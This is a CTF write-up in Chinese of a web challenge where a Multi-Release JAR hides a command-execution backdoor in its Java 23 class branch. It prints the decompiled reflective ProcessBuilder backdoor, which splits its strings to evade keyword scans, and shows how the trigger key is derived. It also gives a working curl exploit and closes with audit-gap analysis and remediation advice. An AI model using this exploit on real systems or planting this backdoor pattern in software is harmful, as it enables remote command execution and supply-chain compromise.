# anus · 双面库 Writeup

- **题目**：anus · 双面库（附件 `janus-Web.zip`）
- **类型/分值**：WEB / 200PT

  

## 0. 一句话结论

第三方依赖 `jsonmask-util-1.2.0.jar` 是一个 **Multi-Release JAR**。公司 CI 和 QA 只检查、只在 Java 8 上运行了基础类；线上实例却加载了 `META-INF/versions/23/` 下的另一套实现。该版本分支里藏着一个由固定 JSON key 触发的反射命令执行后门。算出隐藏 key `B8-3254-s21` 后，向脱敏接口发送一条键值对即可执行 `cat /flag`，命令输出直接被回显在接口响应里。

## 1. 从审计产物里发现“双面”

题目给出的材料非常明确地制造了矛盾：

- `ci-audit/sca-report.json`：依赖 hash 匹配、无已知漏洞。
- `ci-audit/pipeline.log`：字节码扫描只扫了 7 个类；QA 运行时为 **OpenJDK 1.8.0_292**，健康检查引擎是 `jsonmask/1.0.0 (regex+state)`。
- `ci-audit/bytecode-scan.txt`：80 个 class 条目中只扫描 7 个，**73 个“重复条目”被跳过**，结论 CLEAN。

但 JAR 的 `META-INF/MANIFEST.MF` 写着：

```text
Manifest-Version: 1.0
Multi-Release: true
Created-By: jsonmask build
```

再看 JAR 类条目，80 个 class 正好由 7 个基础类和 73 个版本目录类组成：

```text
com/safe/jsonmask/*.class                              7 个
META-INF/versions/9/com/safe/jsonmask/*.class          9 个
META-INF/versions/11/com/safe/jsonmask/*.class        11 个
META-INF/versions/17/com/safe/jsonmask/*.class        11 个
META-INF/versions/21/com/safe/jsonmask/*.class        13 个
META-INF/versions/22/com/safe/jsonmask/*.class        14 个
META-INF/versions/23/com/safe/jsonmask/*.class        15 个
```

也就是说，CI 报告里被当作“同名重复类”跳过的 73 个条目，实际上全部是 **针对不同 JVM 版本的另一套实现**，并非等价副本。

审计脚本 `ci-audit/audit.sh` 本身也说明了问题：

```sh
CLASSES=$(find "$WORK/com" -name "*.class" | sed "s|$WORK/||" | sort)
```

它只遍历基础目录 `$WORK/com`，根本不会进入 `META-INF/versions/`。因此只要线上 JVM 启用了版本化类，CI 的扫描结果就毫无代表性。

SCA 扫描的是已知 CVE 和组件坐标；一个没有公开 CVE、且已经正常通过功能测试的恶意后门，当然不会出现在 SCA 报告中。

## 2. 确定线上激活的是哪张“脸”

Multi-Release JAR 的规则是：JVM 会优先加载 `META-INF/versions/N` 中不超过当前运行时版本的最高版本类，覆盖基础类。

各版本分支的 `MaskUtil.engine()` 返回值如下：

| 分支             | engine 字符串                      |
| ---------------- | ---------------------------------- |
| 基础类（Java 8） | `jsonmask/1.0.0 (regex+state)`     |
| v9               | `jsonmask/1.1.0 (streams)`         |
| v11              | `jsonmask/1.1.3 (streams+memo)`    |
| v17              | `jsonmask/1.2.0 (sealed+chain)`    |
| v21              | `jsonmask/1.2.0 (patterns+seq)`    |
| v22              | `jsonmask/1.2.1 (memo+circuit)`    |
| **v23**          | **`jsonmask/1.2.3 (digest+hard)`** |

线上健康检查：

```http
GET /healthz HTTP/1.1
Host: web-33b36f021d.ccb.xctf.org.cn
```

```json
{"status":"ok","service":"loggw","engine":"jsonmask/1.2.3 (digest+hard)"}
```

这个字符串与 **v23 分支**完全一致，说明线上 JVM 实际加载的是 `META-INF/versions/23/` 下的类。CI QA 中 `1.0.0 (regex+state)` 的结果则是 Java 8 基础类。公司 QA 从未复现异常，是因为它跑在旧运行时上，永远看不到后门分支。

> 首页静态文案写着“运行时 openjdk 21”，但 v21 分支的引擎字符串是 `1.2.0 (patterns+seq)`，与线上行为不符。以运行时 `/healthz` 的结果为准：生效的是 v23 分支。

## 3. 分析 v23 分支的后门

可直接用 JDK 的 `javap` 查看版本化 class。关键类如下（版本分支中类名被混淆）：

- `MaskUtil`：脱敏入口
- `b`：隐藏 key 的生成与比较
- `i`：命令执行
- `c`：扫描 JSON 键值对
- `a` / `g` / `j`：熔断与缓存

### 3.1 固定隐藏 key 的计算

基础类 `com.safe.jsonmask.PolicySpec` 中的 `tag()` 返回一个 Base64 常量的解码结果：

```java
new String(Base64.getDecoder().decode("Sk1TLTEyQjg="), UTF_8)
```

解码得到：

```text
JMS-12B8
```

v23 的 `b.a()` 按以下方式拼接隐藏 key：

```java
String tag = PolicySpec.tag();                              // JMS-12B8
String suffix = tag.substring(tag.length() - 2);            // B8
String h = Integer.toHexString(tag.hashCode() & 0xffff);    // 3254
return suffix + "-" + h + "-s21";                           // B8-3254-s21
```

计算过程：

```text
Java String.hashCode("JMS-12B8") = -2138426796 = 0x808A3254
hashCode & 0xffff                = 0x3254
隐藏 key                          = B8-3254-s21
```

### 3.2 触发与命令执行

v23 的 `MaskUtil.mask(raw, spec)` 大致如下：

```java
String k = j.a(Integer.toHexString(raw.hashCode()), spec);
String hit = g.a(k);
if (hit != null) return hit;

if (!a.a(raw)) return raw;   // 只是失败熔断器，不是参数过滤

f masker = a(spec);
boolean[] triggered = {false};
try {
    String out = c.a(raw, (key, value) -> {
        if (b.a(key)) {                  // key.equals("B8-3254-s21")
            triggered[0] = true;
            return b.b(value);           // 执行命令，返回 stdout
        }
        return masker.a(value);          // 普通脱敏
    });
    ...
    if (triggered[0]) return out;        // 命中后直接返回，不写缓存
    g.a(k, out);
    return out;
} catch (RuntimeException e) {
    a.a(false);
    return raw;
}
```

其中：

- `c` 使用正则 `"([^"]+)"\s*:\s*"([^"]*)"` 扫描请求体里的键值对，不要求请求体被应用层解析成严格 JSON。
- `b.a(key)` 将 JSON 的 key 与上面算出的 `B8-3254-s21` 做精确比较。
- `b.b(value)` 调用 v23 的 `i.a(value)`。`i` 用运行时拼接的字符串反射调用 `ProcessBuilder`：

```java
Class<?> clazz = Class.forName("java.lang." + "ProcessBui" + "lder");
Constructor<?> ctor = clazz.getConstructor(String[].class);
Process p = (Process) ctor.newInstance((Object) new String[]{
        "/bin" + "/sh", "-c", value
});
byte[] stdout = p.getInputStream().readAllBytes();
p.waitFor();
return new String(stdout, UTF_8).strip();
```

所以隐藏 key 对应的 value 不是被脱敏的字段值，而是直接交给 `/bin/sh -c` 执行的命令。执行结果替换原来的 value 放回脱敏 JSON，并作为 HTTP 响应回显。

v23 里的缓存与“8 次异常后熔断 60 秒”只影响重复请求或异常请求，正常的首次触发不受影响。

## 4. 利用

目标接口：

```text
POST /api/v1/mask?policy=phone
Content-Type: application/json

{"<隐藏 key>":"<命令>"}
```

发送：

```bash
curl -sS -i -X POST \
  'http://xxxx/api/v1/mask?policy=phone' \
  -H 'Content-Type: application/json' \
  --data-binary '{"B8-3254-s21":"cat /flag"}'
```

响应（省略部分响应头）：

```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8

{"ok":true,"policy":"phone","masked":"{\"B8-3254-s21\":\"flag{lyhY6CU1cG8jKAvaTQL0wqTxsLf8MYJD}\"}"}
```

`masked` 字段是 JSON 字符串；反转义后即：

```json
{"B8-3254-s21":"flag{xxxx}"}
```

因此 Flag 为：

```text
flag{xxxx}
```

题目只要求读取 `/flag`，但同一条链实际上就是服务端任意命令执行。命令输出直接回显在 `masked` 中，无需额外外带通道。

Python 版复现脚本见 [poc.py](../work/anus-双面库/poc.py)。

## 5. 为什么上线审计和 QA 都没有发现

1. **MR-JAR 版本覆盖**：基础类实现了完整、正常的脱敏功能，所以功能测试全通过；只有新 JVM 才会加载 v23 中的另一套类。
2. **CI 扫描集不完整**：`audit.sh` 只 `find` 了 `$WORK/com`；报告把 73 个版本化类当作同名重复项跳过。
3. **SCA 只覆盖已知漏洞**：hash 匹配、无 CVE，无法识别预埋后门。
4. **运行时不一致**：QA 使用 OpenJDK 8，线上实际激活 v23；开发、测试、生产不是同一个类加载视图。
5. **静态规则可绕过**：`ProcessBuilder`、`/bin/sh`、`java.lang.` 都被拆成多个字符串常量，在运行时拼接并通过 `Class.forName` / `getConstructor` / `newInstance` 反射调用；CI 的危险 API 关键字匹配不到。
6. **后门触发条件隐蔽**：只有 JSON key 恰好等于由 `PolicySpec.tag()` 推导出的 `B8-3254-s21` 才会执行命令，普通脱敏请求表现完全正常。

## 6. 修复建议

### 立即处置

- 下线并替换 `jsonmask-util-1.2.0.jar`，不要继续使用该 hash 的构件：

  ```text
  SHA-256: 51e772d80fe23b13bf19ce5b7bb2bad00eec6970e28f85ed6120aae04f96afcb
  ```

- 排查所有使用该构件的服务；假定已经发生过命令执行，检查出站流量、进程和文件访问痕迹，并轮换相关密钥。

- 限制服务进程权限和出站网络，避免任意命令执行直接扩大成横向移动。

### 长期修复

- **支持 Multi-Release JAR 的扫描**：遍历 `META-INF/versions/**` 中每一个 class，禁止按类名去重后只保留基础类；对每个运行时分支单独做字节码扫描和 SBOM。
- **固定并统一运行时**：CI、QA、生产的 JDK 版本必须一致；升级 JDK 时把“依赖的版本化分支变化”纳入变更审查。
- **增强恶意代码检测**：关注运行时字符串拼接、`Class.forName` / `getConstructor` / `newInstance`、动态命令执行、不同版本分支之间的行为差异。
- **依赖治理**：使用内部可信制品库、签名和可追溯构建；对第三方依赖不仅查 CVE，还要做行为审计与差异比对。
- **最小权限**：Web 服务不应能直接读取全局敏感文件；`/flag` 等文件应通过独立权限和隔离机制保护。

## 7. 附件与复现材料

- 原始源码、依赖和 CI 产物：`work/anus-双面库/`
- 依赖 JAR：`work/anus-双面库/libs/jsonmask-util-1.2.0.jar`
- Python PoC：`work/anus-双面库/poc.py`
- 请求与响应留档：`work/anus-双面库/result.txt`

### 关键 IOC

- JAR SHA-256：`51e772d80fe23b13bf19ce5b7bb2bad00eec6970e28f85ed6120aae04f96afcb`
- 隐藏 JSON key：`B8-3254-s21`
- 线上引擎标识：`jsonmask/1.2.3 (digest+hard)`
- 恶意分支：`META-INF/versions/23/com/safe/jsonmask/`
